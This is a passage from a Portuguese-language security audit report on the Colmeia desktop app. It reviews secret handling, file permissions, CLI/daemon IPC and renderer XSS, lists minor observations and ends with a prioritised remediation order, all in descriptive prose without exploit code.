  - Notas: `confine` lexical + `file` alterável via `notes.update` (achado 6); `Create` usa `slugify` e `SafeName` (bom).
  - Histórico de terminal: `safeName(id)` evita traversal; arquivos `0644` (achado 7).
  - `screenshot`: validação lexical e ausente para `from==""` (achado 8).
- **Permissões de arquivos criados**: ver achado 7 (`0644`/`0755` no Unix; `mode` POSIX ignorado no Windows; `secret` 0600 no Unix).
- **Outros**: `ocshared` sobe `opencode serve --hostname 127.0.0.1 --port 0` com senha aleatória em `OPENCODE_PASSWORD` (48 hex) no ambiente do filho; não loga a senha (`ocLogf` registra URL/erro, não a senha). O binário do OpenCode é de terceiros e não foi auditado quanto a CORS/Origin no servidor local.

### 4) CLI (`cli/` e `daemon/cmd/colmeia`)
- A CLI envia uma linha JSON por conexão ao socket/pipe; `from`/`token` vêm de `COLMEIA_CARD_ID`/`COLMEIA_TOKEN` (`cmd/colmeia/client.go:36-45`).
- Os comandos de CLI não montam shell local: `exec.Command`/socket. O risco de injeção está no daemon ao montar comandos de preset (achados 10/11), não no parsing de argumentos da CLI.
- `preset.new` valida `tool` contra allowlist e `model` com `modelOK` (`api/cmds.go:378-401`); `spawn` valida `model` (`api/cmds.go:510-517`), mas `cwd` só é restrito quando há raiz do workspace (ver acima; com raiz vazia um card/CLI pode pedir qualquer diretório existente).
- Comandos de “usuário” (sem `from`/`token`) são aceitos de qualquer processo do mesmo uid (achado 9), incluindo `screenshot` com caminho arbitrário (achado 8).
- O binário empacotado `cli/colmeia.exe` foi tratado como artefato (não é fonte; não foi executado nem analisado byte a byte).

### 5) Segredos
- **Chaves de API em log/respostas**: não encontrei `log.Printf` com chave; `providersKeySet` mascara a chave na resposta e `sanitizeKeyErr` substitui a chave por versão mascarada em mensagens de erro; `keyring_linux` usa stdin; `keyring_windows` zera o buffer após copiar. Exceção: `keyring_darwin` passa a chave em `argv` (achado 4).
- **Env de processos filhos**: herdado quase integralmente (achado 5), incluindo chaves/tokens do host; injeção opt-in do Provider Hub não remove a variável herdada; `opencode serve` também herda o ambiente completo.
- **Arquivos de config**: `secret` 0600 no Unix, mas `presets.json`, `config.json`, `state.json`, `claude-settings.json`, sessões, notas e histórico ficam 0644/0755 (achado 7); no Windows os `mode` POSIX não geram ACL.
- **Markdown sem sanitizar / XSS no renderer**: `Markdown.tsx` é um renderer próprio que devolve apenas elementos React (`p`, `strong`, `em`, `code`, `pre`, `a`, listas, títulos), sem `dangerouslySetInnerHTML`/`innerHTML`; URLs de link passam por `safeUrl` (`https?://` ou `mailto:`) e autolinks só reconhecem `https?://`. `highlight.tsx` também devolve texto/JSX. Não há `eval`, `new Function`, `iframe` ou `srcdoc` em `src/`. Portanto **não encontrei XSS explorável no renderer atual**; a falta de CSP e a navegação não bloqueada continuam sendo risco de defesa em profundidade (achados 1/12).

---

## Observações adicionais (não elevadas a achado)

- `daemon/internal/api/ui.go:80-97`: `ui.reply` confia no `rid` e não verifica se a conexão que responde é a mesma `c` que fez o pedido; com apenas uma UI anexada o impacto é baixo, mas múltiplas UIs/instâncias anexadas ao mesmo daemon poderiam responder por outra. Recomenda-se comparar `p.c == c`.
- `daemon/internal/api/providers.go:180-209`: checagem de autenticação lê apenas existência/tamanho de arquivos (`auth.json`, `.credentials.json`) e presença de variáveis; não expõe valores. OK.
- `electron/main.ts:483-505`: imagem colada é gravada em `<tmp>/colmeia-paste` com diretório 0700 verificado por uid no Unix e arquivo 0600; no Windows a pasta fica em `os.tmpdir()` (por usuário em instalações padrão) sem checagem de dono/ACL. Baixo risco; considerar `fs.mkdtemp`/DPAPI ou limpeza ao sair.
- `daemon/internal/api/spawn.go:237-248`: define `PSExecutionPolicyPreference=RemoteSigned` no ambiente do card no Windows (escopo do processo, não altera a máquina). Ajuda a rodar shims `.ps1` do npm, mas reduz a política padrão para esses processos; avaliar se é necessário manter.
- `daemon/internal/api/opencode.go:48-68`: `opencodeHelp` usa `exec.LookPath("opencode")` com o `PATH` herdado, enquanto `providers.go` recalcula o `freshPath`; se o PATH do daemon vier de um ambiente adulterado, um binário `opencode` malicioso pode ser executado por `opencode --help`. Depende de controlar o ambiente de inicialização do app; baixo risco.
- `daemon/internal/notes/notes.go:383-409`: `Remove` só remove arquivo do disco se `deleteFile == true` e faz a checagem lexical; após corrigir o achado 6, validar também `EvalSymlinks` nesse ponto.
- `daemon/internal/api/server.go:252-264`: respostas de comandos lentos rodam em goroutine separada; a fila por conexão mantém ordem só dos comandos não lentos. Sem impacto de segurança evidente; cuidado com concorrência em `s.presets` (já há `s.mu` na maioria dos acessos).

---

## Conclusão

Prioridade de correção sugerida:

1. **Achado 1 e 2** (Electron: navegação/CSP/sandbox + validação de remetente e redução do IPC) — maior ganho de segurança por esforço; impede que uma página hostil use a ponte IPC.
2. **Achado 3** (socket privado + autenticação do servidor antes de enviar o segredo).
3. **Achado 5 e 7** (segredos em ambiente e permissões de arquivos sensíveis).
4. **Achados 4, 6, 8, 9 e 10** (Keychain macOS, `notes.update`, screenshot, papel “usuário” sem token, validação de modelos do Hub).
5. **Achados 11 e 12** (quoting de `docsDir` e CSP/sandbox em profundidade).

Comandos de verificação executados com sucesso: `npm run -s typecheck` e `go vet ./...` (em `daemon/`). Nenhuma alteração de código foi feita; este relatório é o único arquivo criado.
